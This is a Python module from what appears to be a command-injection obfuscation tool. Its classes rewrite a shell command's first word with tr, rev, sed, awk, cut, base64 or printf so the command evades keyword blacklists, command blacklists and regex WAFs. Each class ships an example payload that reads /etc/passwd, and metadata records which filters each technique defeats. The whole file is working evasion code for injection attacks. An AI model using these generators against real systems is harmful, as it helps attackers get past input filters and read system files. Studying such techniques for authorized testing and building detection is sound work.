"""Category G — runtime transforms (tr, rev, sed, awk, cut, local base64, printf)."""

from __future__ import annotations

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    BASH_ZSH,
    b64encode,
    choose_marker,
    find_first_command,
    modify_first_command_word,
    require_nonempty,
    require_single_line_ascii,
    tokens_to_text,
)

CATEGORY = "大小写与变换类"


class TrCaseLower(Obfuscator):
    id = "tr_case_herestring"
    name = "tr 大小写还原（here-string）"
    category = CATEGORY
    description = "把全小写命令词转成大写写入 here-string，运行时用 tr 还原为小写。"
    principle = "输入中出现的是大写命令名，经 tr 'A-Z' 'a-z' 得到真实的小写命令名；针对大小写敏感规则有效。"
    example = "$(tr 'A-Z' 'a-z'<<<'CAT') /etc/passwd"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
        "case_sensitive",
    ]
    requires = ["tr"]
    risk_note = "仅支持全小写 ASCII 命令词；<<< 是 Bash/Zsh 语法，dash/sh 不支持；依赖 tr。"
    avoid_when = ["single_quote_filtered", "quotes_filtered", "dollar_filtered", "uppercase_filtered", "lowercase_filtered"]
    recommend_ranks = {"case_sensitive": 1}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        if not command.isascii():
            raise ObfuscationError("tr 大小写技术仅支持 ASCII 命令。")

        def transform(word: str) -> str:
            if word != word.lower():
                raise ObfuscationError("该技术仅支持全小写命令词（大写命令转小写后无法再用 tr 还原）。")
            return f"$(tr 'A-Z' 'a-z'<<<'{word.upper()}')"

        return modify_first_command_word(command, transform)


class TrCasePipe(Obfuscator):
    id = "tr_case_pipe"
    name = "tr 大小写还原（管道）"
    category = CATEGORY
    description = "把全小写命令词转成大写，运行时由 echo|tr 还原。"
    principle = "与 here-string 版本相同，但使用 POSIX 管道，适配 sh/dash。"
    example = "$(echo CAT|tr 'A-Z' 'a-z') /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
        "case_sensitive",
    ]
    requires = ["echo", "tr"]
    risk_note = "仅支持全小写 ASCII 命令词；管道与单引号较多，需要目标有 echo/tr。"
    avoid_when = ["single_quote_filtered", "pipe_filtered", "dollar_filtered", "uppercase_filtered", "lowercase_filtered"]
    recommend_ranks = {"case_sensitive": 2}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        if not command.isascii():
            raise ObfuscationError("tr 大小写技术仅支持 ASCII 命令。")

        def transform(word: str) -> str:
            if word != word.lower():
                raise ObfuscationError("该技术仅支持全小写命令词。")
            return f"$(echo {word.upper()}|tr 'A-Z' 'a-z')"

        return modify_first_command_word(command, transform)


class TrDeleteChars(Obfuscator):
    id = "tr_delete_chars"
    name = "tr -d 删除干扰字符"
    category = CATEGORY
    description = "在命令词字符之间插入干扰字符 X，运行时 echo|tr -d X 删除。"
    principle = "书写时命令名不含连续原文，删除操作在命令替换中还原。"
    example = "$(echo cXaXt|tr -d X) /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["echo", "tr"]
    risk_note = "使用管道与命令替换；只换首个裸命令词。干扰字符会从候选中自动选取，避免与名字冲突。"
    avoid_when = ["dollar_filtered", "pipe_filtered", "uppercase_filtered"]
    recommend_ranks = {"regex_waf": 3}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            if len(word) < 2:
                raise ObfuscationError("命令词太短，无法插入删除标记。")
            marker = choose_marker(word, "XQZJ")
            return f"$(echo {marker.join(word)}|tr -d {marker})"

        return modify_first_command_word(command, transform)


class RevHereString(Obfuscator):
    id = "rev_herestring"
    name = "rev 反转 + here-string"
    category = CATEGORY
    description = "把命令词反转后放入 here-string，运行时 rev 再反转回来。"
    principle = "rev 按行反转字符；命令替换/here-string 自动加换行，rev 后命令替换去掉尾换行。"
    example = "$(rev<<<'tac') /etc/passwd"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["rev"]
    risk_note = "依赖 rev 与 here-string（Bash/Zsh）；仅反转首个 ASCII 裸命令词。"
    avoid_when = ["single_quote_filtered", "quotes_filtered", "dollar_filtered"]
    recommend_ranks = {"keyword_blacklist": 6}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        require_single_line_ascii(command, "rev<<<")

        def transform(word: str) -> str:
            return f"$(rev<<<'{word[::-1]}')"

        return modify_first_command_word(command, transform)


class SedReplace(Obfuscator):
    id = "sed_replace"
    name = "sed 运行时替换"
    category = CATEGORY
    description = "将命令词中间的一个字母换成干扰标记，运行时 echo|sed 替换回来。"
    principle = "输入中命令名的单个字符被替换，运行时由 sed 还原。"
    example = "$(echo cXt|sed s/X/a/g) /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
        "case_sensitive",
    ]
    requires = ["echo", "sed"]
    risk_note = "使用 echo|sed 管道与命令替换；仅处理含 ASCII 字母的首个裸命令词。"
    avoid_when = ["dollar_filtered", "pipe_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            letters = [index for index, char in enumerate(word) if char.isascii() and char.isalpha()]
            if not letters:
                raise ObfuscationError("命令词中没有可用于 sed 替换的 ASCII 字母。")
            middle = len(word) // 2
            target_index = min(letters, key=lambda index: (abs(index - middle), index))
            target = word[target_index]
            marker = choose_marker(word, "XQZJ")
            changed = word.replace(target, marker)
            return f"$(echo {changed}|sed s/{marker}/{target}/g)"

        return modify_first_command_word(command, transform)


class AwkConstruct(Obfuscator):
    id = "awk_construct"
    name = "awk 运行时构造命令词"
    category = CATEGORY
    description = "用 awk 的 BEGIN{print \"cat\"} 在运行时输出命令名。"
    principle = "字面命令名只出现在 awk 字符串里，由命令替换取出执行。"
    example = "$(awk 'BEGIN{print \"cat\"}') /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "backslash_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["awk"]
    risk_note = "依赖 awk；同时包含单引号、双引号、花括号和命令替换。仅替换首个裸命令词。"
    avoid_when = ["single_quote_filtered", "double_quote_filtered", "quotes_filtered", "brace_filtered", "dollar_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return modify_first_command_word(command, lambda word: f"$(awk 'BEGIN{{print \"{word}\"}}')")


class CutConcat(Obfuscator):
    id = "cut_concat"
    name = "cut 分段 + tr 去分隔符"
    category = CATEGORY
    description = "用分隔符拆开命令词，cut 保留全部字段，tr -d 删除分隔符得到原词。"
    principle = "命令名被切成多个字段；cut 与 tr 共同完成运行时拼接。"
    example = "$(echo c-a-t|cut -d'-' -f1-|tr -d '-') /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["echo", "cut", "tr"]
    risk_note = "使用管道、单引号、命令替换和数字 1；分隔符会自动选择命令词中不存在的字符。"
    avoid_when = ["single_quote_filtered", "quotes_filtered", "dollar_filtered", "digits_filtered", "pipe_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)

        def transform(word: str) -> str:
            separator = next((candidate for candidate in "-_,:" if candidate not in word), None)
            if separator is None:
                raise ObfuscationError("命令词包含所有候选分隔符（- _ , :），无法应用 cut 拼接。")
            fields = separator.join(word)
            return (
                f"$(echo {fields}|cut -d'{separator}' -f1-|tr -d '{separator}')"
            )

        return modify_first_command_word(command, transform)


class Base64LocalCommand(Obfuscator):
    id = "b64_local_cmd"
    name = "局部 Base64（仅命令名）"
    category = CATEGORY
    description = "只把首个裸命令词做 Base64，运行时 echo|base64 -d 还原，参数保持明文。"
    principle = "命令名不再是明文，但路径和参数可以继续用其它技术分别变形。"
    example = "$(echo Y2F0|base64 -d) /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["echo", "base64"]
    risk_note = "使用管道与命令替换；仅替换首个裸命令词。Base64 串可能命中编码特征。"
    avoid_when = ["dollar_filtered", "pipe_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return modify_first_command_word(command, lambda word: f"$(echo {b64encode(word)}|base64 -d)")


class PrintfFormat(Obfuscator):
    id = "printf_format"
    name = "printf 格式化参数拼接"
    category = CATEGORY
    description = "把命令词的每个字符作为独立参数，用 printf 的连续 %s 格式化拼接。"
    principle = "命令名不以连续文本出现；printf 在命令替换内逐个输出字符。"
    example = "$(printf %s%s%s c a t) /etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "double_quote_filtered",
        "brace_filtered",
        "dot_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "regex_waf",
    ]
    requires = ["printf"]
    risk_note = "使用命令替换和多个空格分隔的参数，需要与空格绕过技术组合；仅支持裸命令词。"
    avoid_when = ["dollar_filtered", "space_filtered", "single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return modify_first_command_word(
            command, lambda word: "$(printf " + "%s" * len(word) + " " + " ".join(word) + ")"
        )
